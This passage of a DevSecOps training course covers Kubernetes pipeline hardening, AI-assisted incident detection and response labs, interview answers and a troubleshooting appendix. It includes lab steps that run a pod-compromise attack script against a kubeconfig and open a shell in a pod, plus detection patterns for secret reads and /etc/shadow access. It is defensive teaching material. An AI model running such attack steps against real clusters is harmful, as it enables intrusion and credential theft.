Bandit, CodeQL. **SCA** (software composition analysis): finds known CVEs and
licence issues in dependencies, e.g. Trivy, Dependabot, Snyk. **DAST**:
tests the running app from outside, e.g. OWASP ZAP, Burp. **IaC scanning**:
checks infrastructure code and manifests, e.g. Hadolint (Dockerfiles), Trivy
config, Checkov, Kubescape, Conftest. Each sees things the others can't.
</details>

**3. What is an SBOM, and why do companies need one?**

<details><summary>Model answer</summary>

A **Software Bill of Materials** lists every component and version inside an
artifact (here, a CycloneDX SBOM of the image from `make sbom`). When a new
critical CVE appears (Log4Shell is the classic example), you can search your
SBOMs to know in minutes which images are affected, instead of guessing.
Regulators and customers increasingly require them.
</details>

**4. What's in a hardened Kubernetes pod spec?**

<details><summary>Model answer</summary>

`runAsNonRoot: true` with a fixed UID, `readOnlyRootFilesystem: true`,
`allowPrivilegeEscalation: false`, `capabilities: drop: ["ALL"]`, a
`seccompProfile` (`RuntimeDefault`), CPU/memory requests and limits, readiness
and liveness probes, `automountServiceAccountToken: false` (unless the app
needs the API), an image pinned by digest, and a NetworkPolicy limiting traffic.
</details>

#### Applied

**5. How does GitHub Actions OIDC federation work, step by step?**

<details><summary>Model answer</summary>

1) The job asks GitHub for an **OIDC token** (needs `permissions: id-token:
write`). 2) GitHub returns a short-lived signed JWT with claims such as `repo`,
`ref`, `environment` and an `aud` (audience). 3) The job presents it to the
target (cloud IAM, or here the Kubernetes API server). 4) The target verifies
the signature against GitHub's public keys and checks the claims match its
trust policy (this repo, `main`, `environment: dev`). 5) It grants a
short-lived, least-privilege identity. No secret is stored anywhere.
</details>

**6. A scanner fails the build with a HIGH CVE in a base image. What do you do?**

<details><summary>Model answer</summary>

Check whether a **fix exists** (our gate uses `--ignore-unfixed`, so it does):
update the base image or package and rebuild. If it can't be fixed right now,
assess real exploitability (is the vulnerable code reachable? is it exposed?),
then either fix urgently or record a **time-limited, documented exception**
with an owner. Never just disable the gate. Pin and regularly refresh base
images (Dependabot/Renovate) so this happens less.
</details>

**7. How do you stop the pipeline itself from becoming the attack path?**

<details><summary>Model answer</summary>

Least-privilege `GITHUB_TOKEN` (`contents: read` by default), actions pinned to
**commit SHAs**, no untrusted input in `run:` (use `env:`), no long-lived
secrets (OIDC), `persist-credentials: false` on checkout, ephemeral and
isolated runners, protected branches and environments with reviewers, and
linting the workflows themselves (actionlint, zizmor), all of which Lab 14 does.
</details>

**8. Gatekeeper vs Kyverno: how would you choose?**

<details><summary>Model answer</summary>

Both are Kubernetes admission controllers. **Gatekeeper** uses OPA and the
**Rego** language: very powerful, and Rego is reusable outside Kubernetes (e.g.
conftest in CI, as in this course). **Kyverno** writes policies as Kubernetes
YAML, which most teams find easier, and can also mutate and generate resources
and verify image signatures natively. Choose based on team skills, existing
OPA use and whether you need mutation or signature verification built in.
</details>

#### Design and senior-level

**9. Design the security gates for a pipeline. Where does each check go, and which ones block?**

<details><summary>Model answer</summary>

**Pre-commit / IDE:** secret scanning, linters (fast, advisory). **PR (CI):**
SAST, SCA, IaC/policy, workflow lint: **block** on high-confidence findings
with available fixes. **Build:** image scan, SBOM, **sign** by digest.
**Deploy:** verify signature, deploy by digest, required approval for prod.
**Admission:** Pod Security + policy engine (**always enforced**).
**Runtime:** DAST, audit logs, runtime detection (Falco), alerting. Block on
what you can act on; track the rest, or people learn to ignore the pipeline.
</details>

**10. Explain SLSA and how this course's pipeline relates to it.**

<details><summary>Model answer</summary>

**SLSA** (Supply-chain Levels for Software Artifacts) is a framework of
increasing guarantees about *how* an artifact was built: scripted builds,
build **provenance** (signed metadata about the source, builder and steps),
hardened and isolated build platforms. This course covers key pieces: builds
run only from the pipeline, images are signed with an identity tied to the
repo's workflow (cosign keyless), deployed by digest, and verified before
deploy. Reaching higher SLSA levels would add signed provenance attestations
and isolated, ephemeral build runners.
</details>

**11. How do you handle false positives and exceptions without weakening security?**

<details><summary>Model answer</summary>

Triage each finding: is it real, is it reachable, is it exploitable? Suppress
a false positive **narrowly** (one rule, one line or path), with a comment
explaining why, as `21-cd.yml` does for zizmor's `workflow_run` warning. Real
risks you can't fix yet get a **time-limited exception** with an owner and a
ticket. Review exceptions regularly, and tune rules that are noisy. A gate that
cries wolf gets disabled, which is worse than no gate.
</details>

**12. How would you secure a multi-tenant cluster where several teams deploy?**

<details><summary>Model answer</summary>

A namespace per team with RBAC scoped to it, Pod Security `restricted`
everywhere, NetworkPolicies (default deny), ResourceQuotas and LimitRanges,
admission policies (allowed registries, signed images only, no privileged
pods), separate deploy identities per team and environment (OIDC with claims),
audit logging, and centrally managed policy with tracked exceptions. For strong
isolation between untrusted tenants, use separate clusters.
</details>

### References for Part 3

- [GitHub Actions OIDC](https://docs.github.com/en/actions/concepts/security/openid-connect)
- [Security hardening for GitHub Actions](https://docs.github.com/en/actions/reference/security/secure-use)
- [Kubernetes Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
- [Kubernetes Pod Security Admission](https://kubernetes.io/docs/concepts/security/pod-security-admission/)
- [Kubernetes securityContext](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [OPA Gatekeeper](https://open-policy-agent.github.io/gatekeeper/website/docs/)
- [Conftest](https://www.conftest.dev/)
- [Trivy](https://trivy.dev/)
- [Semgrep](https://semgrep.dev/docs/)
- [Gitleaks](https://github.com/gitleaks/gitleaks)
- [Hadolint](https://github.com/hadolint/hadolint)
- [actionlint](https://github.com/rhysd/actionlint)
- [zizmor](https://docs.zizmor.sh/)
- [Kubescape](https://kubescape.io/docs/)
- [kube-bench](https://github.com/aquasecurity/kube-bench)
- [CIS Kubernetes Benchmark](https://www.cisecurity.org/benchmark/kubernetes)
- [Sigstore cosign](https://docs.sigstore.dev/)
- [OWASP ZAP](https://www.zaproxy.org/docs/)
- [SLSA supply-chain framework](https://slsa.dev/)

**Next:** [Part 4 — Detect & respond →](#part-4--detect--respond-with-ai-aiops) · [↑ Contents](#contents)


---

# Part 4 — Detect & respond, with AI (AIOps)

Prevention fails eventually. This part is about **knowing** when it does, and
using an LLM (a large language model — here, Claude) to turn raw signals into
something a human can act on fast. "AIOps" = using AI to help operate and
defend a system.

**Where the signals come from** — three sources, all already running:

- the **Kubernetes API audit log** — a record of every action taken against the
  cluster (wired up by `make up`);
- **Gatekeeper audit** — the policy violations Gatekeeper sees;
- the **scanners** from Part 3 — their findings (in a format called **SARIF**).

And three AI tools (in `ai/`) that read those signals. They use Claude
(`claude-opus-5-5`); install the SDK (`python3 -m pip install anthropic`, ideally
in a virtualenv) and set `ANTHROPIC_API_KEY` (export it in your shell). **Without a
key they print the exact prompt they *would* send**, so you can still follow
along and see the inputs — you just don't get the generated answer.

---

## Lab 18 — Detect the attack in the audit log

**What you're doing:** generating some attacker activity, then turning the raw
audit log into a short list of ranked findings.

```bash
# generate some signal (either works):
kubectl --context kind-devsecops -n dev exec deploy/kubenotes -- id || true
attack/a2-pod-compromise/exploit.sh ~/.kube/config dev   # most steps now fail — that's the point

make audit        # the raw audit log tail
make detect       # detect/detect.py turns it into ranked findings
cat detect/findings.json
```

- The first commands *do something* the cluster records (open a shell in a pod;
  run the A2 attack — which mostly fails now, which is the point).
- `make audit` shows the raw log (dense JSON).
- `make detect` runs a small Python program that reads that log and flags the
  attacker's exact moves.

`detect/detect.py` flags: a shell opened in a pod (`RUNTIME-EXEC`), Secret reads
(`SECRET-ACCESS`), rogue pod creation, RBAC changes, and a pipeline identity
acting in the **wrong environment** (`OIDC-CROSS-ENV`). Items that are just RBAC
correctly **denying** the attacker show up as `INFO` — your Part 3 controls,
working, on the record.

---

## Lab 19 — AI incident response

**What you're doing:** handing those findings to an AI "incident doctor" that
writes a real incident report — summary, timeline, blast radius, containment
commands, and the one control that would have prevented it.

```bash
make incident                 # detect + AI report to your terminal
make incident ALERT=--alert   # also open a GitHub issue (and Slack if SLACK_WEBHOOK_URL is set)
```

Without an API key you'll see the exact prompt (the findings + instructions)
that *would* be sent — useful for understanding what the AI is reasoning over.

---

## Lab 20 — AI build doctor

**What you're doing:** when a CI build fails, instead of reading 500 log lines,
you get an AI diagnosis. `30-ai-build-doctor.yml` runs on any CI failure and
posts a root-cause + fix comment. Try it locally against any failing log:

```bash
mkdir -p reports                          # tee needs the folder to exist
make scan 2>&1 | tee reports/build.log    # (fails if a scanner finds something)
make ai-doctor LOG=reports/build.log
```

- `make scan 2>&1 | tee reports/build.log` runs the scans and saves their output
  to a log file (`tee` both shows and saves it).
- `make ai-doctor LOG=...` feeds that log to the AI.

It names the failing step, the root cause, a copy-pasteable fix, and one change
to stop it recurring — and if the failure is a **scanner doing its job**, it
says so: fix the code, not the gate.

To wire it into GitHub, turn the workflow on and add the key as a secret:

```bash
cp ci/workflows/30-ai-build-doctor.yml .github/workflows/
git add .github/workflows/30-ai-build-doctor.yml
git commit -m "AI build doctor" && git push
gh secret set ANTHROPIC_API_KEY
```

---

## Lab 21 — AI security triage

**What you're doing:** turning a wall of scanner output into a ranked,
deduplicated fix list — judged by real exploitability, not just raw severity, so
you fix what actually matters first.

```bash
make scan
make triage
```

---

## Lab 22 (optional, advanced) — runtime detection with Falco

**What you're doing (optional):** adding a second pair of eyes. The audit log
sees the **API**; [Falco](https://falco.org) sees **syscalls** inside containers
— a shell spawning, a sensitive file read, an outbound connection a miner makes
— even when nothing touches the API. See `detect/falco/README.md`. Falco needs a
Linux kernel path (eBPF); on Docker Desktop it can be finicky, which is why the
audit-log detector above is the lab's dependable core.

---

### What you built: AIOps

- **Detection** from audit logs + admission + scanners, ranked by a simple rule engine.
- **Response**: an LLM that explains failures and incidents and alerts the right channel.
- **The full loop**: build → attack → govern → **detect → respond** — and back to a fix.

### Go back and measure yourself

Re-run all three Part 2 attacks against the finished platform:

- A1 injection → `scan-workflows` blocks the workflow; there's no kubeconfig to steal (OIDC).
- A2 pod takeover → non-root + no token + Pod Security + Gatekeeper stop it; the audit log + AI catch the attempt.
- A3 image swap → digest + signature verification + Gatekeeper refuse it.

That gap — between Part 1 and now — is the whole course.

## Part 4 recap — what you learned

You've finished the course. Prevention (Part 3) makes attacks hard; detection
and response (Part 4) make sure that when something gets through, you **know**
fast and **act** well.

### What you did, lab by lab

| Lab | What you did | Why it matters |
|---|---|---|
| 18 | Turned the Kubernetes audit log into ranked findings (`make detect`) | You can't respond to what you can't see |
| 19 | Generated an AI incident report from those findings (`make incident`) | Summary, timeline, blast radius and containment in minutes, not hours |
| 20 | AI diagnosis of failed builds (`make ai-doctor`, `30-ai-build-doctor.yml`) | Less time reading logs; "a scanner doing its job" is called out, not bypassed |
| 21 | AI triage of scanner output (`make triage`) | Fix what's actually exploitable first |
| 22 | (Optional) Falco runtime detection | Sees syscalls inside containers, which the API audit log can't |

### How detection and response fit together

```mermaid
flowchart LR
  subgraph signals[Signals]
    audit[Kubernetes API<br/>audit log]
    gk[Gatekeeper<br/>audit]
    sarif[Scanner results<br/>SARIF]
    falco[Falco syscalls<br/>optional]
  end

  audit --> detect["detect/detect.py<br/>rules → findings.json"]
  detect --> ir["AI incident report<br/>make incident"]
  sarif --> triage["AI triage<br/>make triage"]
  log[Failed CI log] --> doctor["AI build doctor<br/>make ai-doctor"]
  gk -.-> ir
  falco -.-> ir

  ir --> alert["GitHub issue / Slack<br/>ALERT=--alert"]
  alert --> human([On-call engineer])
  triage --> human
  doctor --> human
  human --> fix[Contain, fix,<br/>add a control]
```

The detector rules map straight to the Part 2 attacks:

| Finding | Severity | What it means | Part 2 link |
|---|---|---|---|
| `RUNTIME-EXEC` | critical | Someone opened a shell in a pod | A2 |
| `SECRET-ACCESS` | high | A Secret was read | A2 |
| `POD-CREATE` | medium | A pod was created (rogue pod?) | A2 |
| `RBAC-CHANGE` | high | Roles or bindings changed (persistence?) | A2 |
| `OIDC-CROSS-ENV` | critical | A pipeline identity acted in the wrong environment | A1 after Part 3 |
| `RBAC-DENIED` | info | The attacker was **refused**: your Part 3 controls working | All |

### This lab vs a real company

| In this lab | In a real company | Examples |
|---|---|---|
| kind audit log file + `make audit` | Control-plane audit logs shipped to central storage | EKS logs to CloudWatch, AKS to Azure Monitor, GKE to Cloud Logging |
| `detect/detect.py` rules | Detection rules in a **SIEM** | Splunk, Microsoft Sentinel, Elastic Security, Google SecOps |
| Falco (optional) | Runtime threat detection | Falco, Sysdig Secure, Amazon GuardDuty EKS Runtime Monitoring, Microsoft Defender for Containers |
| `ALERT=--alert` → GitHub issue / Slack | Paging and incident management | PagerDuty, Opsgenie, incident channels |
| AI incident report / triage | AI assistants inside security tools, plus **SOAR** playbooks that automate containment | AI features in SIEM/SOAR platforms, custom LLM tooling |
| You run `make detect` by hand | Detection runs continuously, 24/7, with an on-call rotation | A SOC or a platform/security on-call team |

### Commands you used in Part 4

| Command | What it does |
|---|---|
| `make audit` | Show the end of the raw Kubernetes audit log |
| `make detect` | Turn the audit log into ranked findings (`detect/findings.json`) |
| `make incident` / `make incident ALERT=--alert` | AI incident report / also open a GitHub issue (and Slack) |
| `make ai-doctor LOG=reports/build.log` | AI diagnosis of a failed build log |
| `make triage` | AI-prioritised fix list from the scan reports |

### Check yourself

You've mastered the course if you can answer these without looking:

1. What does the Kubernetes audit log record, and what can't it see?
2. Why do `RBAC-DENIED` findings show up as `INFO`, and why keep them at all?
3. What should the AI incident report contain, and who makes the final decisions?
4. The AI build doctor says a build failed because a scanner found a real issue. What's the right fix?
5. Why is "prevention" (Part 3) not enough on its own?
6. What could go wrong when you send logs to an LLM?

<details>
<summary><b>Show answers</b> (try first, then check)</summary>

**1. What does the audit log record, and what can't it see?**
Every request to the Kubernetes **API**: who did what, to which resource, and
whether it was allowed (`kubectl exec`, reading Secrets, creating pods, RBAC
changes). It can't see what happens **inside** a container once a process is
running (files read, network connections, a miner starting). That's what
runtime tools like Falco add.

**2. Why are `RBAC-DENIED` findings `INFO`?**
They're attempts your controls **blocked**, so there's no damage to respond to
urgently. They still matter: they prove the controls work, and a burst of
denials is often the first sign that someone is probing the system.

**3. What's in the AI incident report, and who decides?**
A summary, a timeline, the blast radius, containment commands, and the one
control that would have prevented the incident. A **human** decides: the AI
speeds up understanding, but the on-call engineer verifies the facts and
chooses what to run, especially for destructive containment steps.

**4. The scanner found a real issue. What's the fix?**
Fix the **code** (or the dependency, image or manifest), not the gate. The
build doctor is designed to say exactly that. Disabling or bypassing a scanner
to get a green build reopens the hole Part 3 closed.

**5. Why isn't prevention enough?**
No set of controls is perfect: a new vulnerability, a misconfiguration, a
stolen laptop. Assume breach: you need to **detect** quickly and **respond**
well to limit the damage. The measure that matters is how fast you notice and
contain, not just whether you were attacked.

**6. What could go wrong when sending logs to an LLM?**
**Data exposure:** logs can contain secrets, tokens or personal data, so redact
first and use an approved provider. **Prompt injection:** attacker-controlled
text inside logs (a pod name, an issue title) can try to steer the model, so
treat its output as advice, never auto-execute it. **Hallucination:** the
model can be confidently wrong, so verify against the raw evidence.

</details>

### Interview questions — Part 4

Detection, incident response and AI in operations are growing interview
topics. Answer out loud, then open the model answer.

#### Fundamentals

**1. What is Kubernetes audit logging, and how do you configure it?**

<details><summary>Model answer</summary>

The API server records requests according to an **audit policy** that sets,
per resource and verb, a level: `None`, `Metadata`, `Request` or
`RequestResponse`. Logs go to a file or a webhook. Typical policy: `Metadata`
for most things, `Request`/`RequestResponse` for sensitive actions (Secrets
access at `Metadata` only, so secret values aren't logged), and `None` for
noisy read-only health checks. Managed clusters expose this as a setting (e.g.
EKS control-plane logging).
</details>

**2. Detection vs prevention: why do you need both?**

<details><summary>Model answer</summary>

Prevention reduces how often attacks succeed; detection limits how long a
successful one goes unnoticed. Security incidents often go undetected for
days or weeks, and that time is when most damage happens. Good teams measure
**MTTD** (mean time to detect) and **MTTR** (mean time to respond/recover) and
work to shrink both.
</details>

**3. What's the difference between a SIEM and SOAR?**

<details><summary>Model answer</summary>

A **SIEM** collects logs from everywhere, correlates them and raises alerts
from detection rules (Splunk, Sentinel, Elastic). **SOAR** automates the
response: playbooks that enrich an alert, open tickets, isolate a host or
revoke a credential, often with a human approval step. SIEM answers "what's
happening?"; SOAR answers "what do we do, quickly and consistently?".
</details>

**4. What does Falco detect that the audit log can't?**

<details><summary>Model answer</summary>

Falco watches **system calls** from containers (via eBPF or a kernel module):
a shell spawned in a container, reads of sensitive files like `/etc/shadow`,
unexpected outbound connections (e.g. a cryptominer calling its pool), writes
to binary directories. These happen inside the container without any
Kubernetes API call, so the audit log never sees them.
</details>

#### Applied

**5. Walk me through responding to "a shell was opened in a production pod".**

<details><summary>Model answer</summary>

1) **Triage:** who did it (user or service account), from where, and is it
expected (a known debugging session)? Check the audit log. 2) **Contain:** if
it's not legitimate, isolate the pod (NetworkPolicy), revoke the identity's
access, rotate any credentials the pod could reach. 3) **Preserve evidence**
before deleting things: logs, the pod spec, a copy of the container filesystem
if possible. 4) **Eradicate:** redeploy from a known-good, signed image;
remove anything the attacker created (pods, RBAC, keys). 5) **Recover** and
monitor closely. 6) **Post-mortem:** root cause, and which control would have
stopped it.
</details>

**6. How do you reduce alert fatigue?**

<details><summary>Model answer</summary>

Tune rules using real data, suppress known-good activity narrowly, rank by
severity *and* context (prod vs dev, privileged vs not), group related alerts
into one incident, route each alert to an owner, and make every alert
actionable (if nobody would act on it, it shouldn't page anyone). Track the
false-positive rate per rule and fix or delete the noisy ones.
</details>

**7. How would you use an LLM safely in operations?**

<details><summary>Model answer</summary>

Use it to **summarise and explain** (incident reports, build failures, scanner
triage), keeping a human in the loop for decisions and any destructive action.
Redact secrets and personal data before sending, use an approved provider with
proper data agreements, treat log content as untrusted (prompt injection), log
what was sent and returned, and always link the AI's claims back to the raw
evidence so engineers can verify them.
</details>

**8. What metrics would you track for a security and detection program?**

<details><summary>Model answer</summary>

**MTTD** and **MTTR**; number of incidents by severity; false-positive rate per
detection rule; percentage of critical/high vulnerabilities fixed within the
agreed time (SLA); deployment coverage of controls (how many namespaces have
Pod Security `restricted`, how many images are signed); and how many findings
are caught in CI versus in production (a measure of how well shift left works).
</details>

#### Design and senior-level

**9. Design logging and detection for EKS (or AKS/GKE).**

<details><summary>Model answer</summary>

Enable control-plane **audit logs** and ship them, plus node, application and
cloud audit logs (CloudTrail / Activity Log), to a central SIEM. Add runtime
detection (Falco or the cloud's runtime monitoring). Write detections for the
high-value moves: exec into pods, Secret reads, RBAC changes, privileged pods,
new cluster-admin bindings, access from unusual identities or networks. Route
alerts by severity to on-call with runbooks, automate safe containment steps
(SOAR), and test the whole thing regularly by replaying attacks, just as you
did with Part 2.
</details>

**10. What is "assume breach", and how does it change architecture decisions?**

<details><summary>Model answer</summary>

Design as if an attacker is already inside some component. That leads to least
privilege everywhere, short-lived credentials (OIDC), segmentation (namespaces
with NetworkPolicies, separate accounts per environment), no shared secrets,
signed artifacts verified at deploy, and strong logging, so a breach of one
part stays small and visible. This course follows that idea: Part 3 shrinks
the blast radius, Part 4 makes the attempt visible.
</details>

**11. How do you test that your detections actually work?**

<details><summary>Model answer</summary>

Simulate the attacks and check the alerts fire: re-run attack scripts (as in
Part 2 and Lab 18), use adversary-emulation tools mapped to **MITRE ATT&CK**,
run purple-team exercises (attackers and defenders together), and add
regression tests for detection rules (sample log in, expected finding out).
Track detection coverage against ATT&CK techniques and fix the gaps.
</details>

**12. What are the risks of letting AI take automatic actions during an incident?**

<details><summary>Model answer</summary>

A wrong diagnosis can trigger a harmful action (deleting the wrong resources,
or causing an outage worse than the incident). Attacker-controlled data in logs
can manipulate the model (prompt injection), possibly into helping the attack.
Actions may be hard to audit or reverse. The safe pattern: AI suggests, a human
approves, automation executes only pre-approved, reversible playbooks, and
everything is logged.
</details>

### References for Part 4

- [Kubernetes auditing](https://kubernetes.io/docs/tasks/debug/debug-cluster/audit/)
- [Falco](https://falco.org/docs/)
- [MITRE ATT&CK](https://attack.mitre.org/)
- [NIST SP 800-61: incident response](https://csrc.nist.gov/pubs/sp/800/61/r3/final)
- [OWASP Top 10 for LLM applications](https://genai.owasp.org/llm-top-10/)

**Next:** [Appendix — troubleshooting, scenarios & glossary →](#appendix--troubleshooting-scenarios--glossary) · [↑ Contents](#contents)


---

# Appendix — troubleshooting, scenarios & glossary

## 7. When it doesn't work (the playbook)

This is normal. Work through it calmly — it is part of the learning.

**First, always try these three:**
```bash
make status                 # what's actually running right now
make down && make up        # the universal reset; fixes most cluster weirdness
docker ps                   # is Docker even running? is the registry up?
```

**Common issues:**

| Symptom | Likely cause | Fix |
|---------|-------------|-----|
| `cannot connect to the Docker daemon` | Docker isn't running | start Docker Desktop / the engine, retry |
| `make up` hangs or the cluster is unhealthy | low memory | free up RAM (~8 GB), `make down && make up` |
| `kind: command not found` | tool not on PATH | re-run the install step for that tool |
| a scanner "fails" | **often correct!** it found a real issue | read what it reported before assuming it's broken |
| `make scan-workflows` fails | **by design** — it flags the deliberately-insecure Part 1 workflow | expected; not a regression |
| GitHub Actions won't run | workflows must be at the repo **root** | you ran `new-lab-repo.sh`? work inside `~/practice-lab-<name>`, not the subfolder |
| the AI labs do nothing | no `ANTHROPIC_API_KEY` | expected — they print the prompt instead; set the key to see answers |
| pod stuck / weird cluster state | drifted between parts | `make down && make up` restores the baseline |

**Golden rule:** a scanner or a policy **refusing** something is usually it
working, not failing. Read the message. In this course, "it blocked me" is
frequently the lesson.

Still stuck after the three resets? Note the exact command and the exact error,
and check that part's lab file — most steps have a "what this did" explanation
right after them.

---

## 8. Keep track of your progress

Tick these off as you go:

- [ ] **Setup** — all six tools print a version; `gh auth status` is logged in
- [ ] **Project** — `make up` done; `make status` shows ✔; pushed to your repo
- [ ] **Part 1** — a push auto-deploys; `curl localhost:8080/version` answers
- [ ] **Part 2** — stolen kubeconfig in `attack/loot/`; ran `attack/reset.sh`
- [ ] **Part 3** — `make scan` green; Gatekeeper denies insecure; digest deploy serves
- [ ] **Part 4** — attack re-run is flagged in `detect/findings.json`; incident report produced
- [ ] **Scenarios** — completed at least 3 of the 10 case studies
- [ ] **Tear down** — `make down` when finished

---

## 9. After the labs — the 10 case scenarios

Once you've finished the parts, `scenarios/` has ten short, self-contained
stories that follow one shape:

> **Story → Break** (introduce a real problem) **→ Observe → Which tool catches
> it → Fix → Why it matters**

They're how you *practise*: not "here is a control" but "here's a Tuesday,
something is wrong, go find it." Each is reversible (a `reset` /
`git checkout` restores the repo). Examples: a key committed to git (Gitleaks),
a `:latest` 2 a.m. hotfix (Gatekeeper + digests), a leaked kubeconfig (OIDC +
RBAC), an unsigned image (cosign verify), a shell in a pod (audit log + AI).

See [`scenarios/README.md`](scenarios/README.md) for the full list.

---

## 10. Mini-glossary (for the brand-new)

- **Container** — a packaged app + its dependencies that runs the same
  everywhere. Docker runs them.
- **Kubernetes (k8s)** — software that runs and manages many containers across
  machines. **kind** is a tiny Kubernetes running inside Docker on your laptop.
- **Pod** — the smallest unit Kubernetes runs; think "one running instance of
  your app."
- **Registry** — storage for built container images. You run one locally at
  `localhost:5001`.
- **CI/CD** — Continuous Integration / Continuous Delivery: automatically test,
  build, and deploy on every code change.
- **CI == local** — every pipeline step here is a `make` target that runs the
  same container on your laptop and in GitHub Actions, so "green locally" means
  "green in CI."
- **Shift-left** — run security checks early (on the code / in the PR) instead
  of after deploy.
- **OIDC federation** — GitHub proves its identity to the cluster and gets a
  **short-lived** token, so there's no long-lived password to steal.
- **Admission control** — the cluster inspecting and allowing/denying what you
  try to deploy (Pod Security, OPA Gatekeeper).
- **SBOM** — a Software Bill of Materials: a list of everything inside your
  image.
- **DAST** — Dynamic Application Security Testing: scanning the app while it's
  *running* (OWASP ZAP).

---

Ready? Go to **[Section 3](#3-set-up-your-machine-do-this-once)**, then **[Part 1](#part-1--a-plain-cicd-pipeline)** and
start building. Take your time, read the "what this did" notes, and don't skip
the attacks — they're what make the defenses make sense.
